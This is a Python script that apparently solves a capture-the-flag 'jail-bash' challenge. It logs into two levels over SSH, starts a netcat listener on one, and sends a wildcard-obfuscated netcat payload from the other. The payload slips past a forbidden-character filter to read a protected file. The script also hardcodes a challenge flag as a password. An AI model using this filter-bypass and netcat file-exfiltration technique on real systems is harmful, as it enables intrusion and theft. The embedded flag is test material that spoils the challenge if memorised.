#!/usr/bin/env python3
import os
import re
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")
LEVEL6_PASS = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"
PORT = 1111


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 2.0
        time.sleep(0.05)
    return "".join(chunks)


def read_until(chan, marker, seconds=8.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(chunks)
            if marker in text:
                return text
        time.sleep(0.05)
    return "".join(chunks)


def connect(port, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=port,
        username=user,
        password=password,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="vt100", width=180, height=60)
    return client, chan


def send_slow(chan, data, chunk=24, delay=0.03):
    for i in range(0, len(data), chunk):
        chan.sendall(data[i : i + chunk])
        time.sleep(delay)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    transcript = [f"NONCE={nonce}\n"]

    l1_client, l1 = connect(10218, "level1", "level1")
    transcript.append("===== LEVEL1 LISTENER =====\n")
    transcript.append(read_some(l1, 3.0))
    l1.send("bash\n")
    transcript.append("$ bash\n")
    transcript.append(read_until(l1, "level1@jail-bash", 6.0))
    server = f"echo LISTENER_NONCE={nonce}; nc -l -p {PORT}\n"
    send_slow(l1, server)
    transcript.append("$ <level1 python listener>\n")
    listener_boot = read_until(l1, f"LISTENER_NONCE={nonce}", 10.0)
    transcript.append(listener_boot)
    if f"LISTENER_NONCE={nonce}" not in listener_boot:
        transcript.append("LISTENER_DID_NOT_BOOT\n")
        print("".join(transcript), end="")
        return 1

    l6_client, l6 = connect(10253, "level6", LEVEL6_PASS)
    transcript.append("\n===== LEVEL6 SEND =====\n")
    transcript.append(read_until(l6, "Your input:", 5.0))
    payload = f"nc 0 {PORT} </???/??????/????????"
    forbidden = set("behlpvxADFJOUY26!%'*.;>\\_|")
    bad = sorted(ch for ch in payload if ch in forbidden)
    if bad:
        print(f"BAD_PAYLOAD_CHARS={bad}")
        return 2
    l6.sendall(payload + "\n")
    transcript.append(f"$ {payload}\n")
    transcript.append(read_some(l6, 2.0))
    l6.close()
    l6_client.close()

    transcript.append(read_some(l1, 5.0))
    l1.close()
    l1_client.close()

    text = "".join(transcript)
    print(text, end="")
    flags = FLAG_RE.findall(text)
    if not flags:
        print("NO_FLAG")
        print(f"NONCE_ECHO={nonce}")
        return 1
    print(f"LEVEL6_FLAG={flags[-1]}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
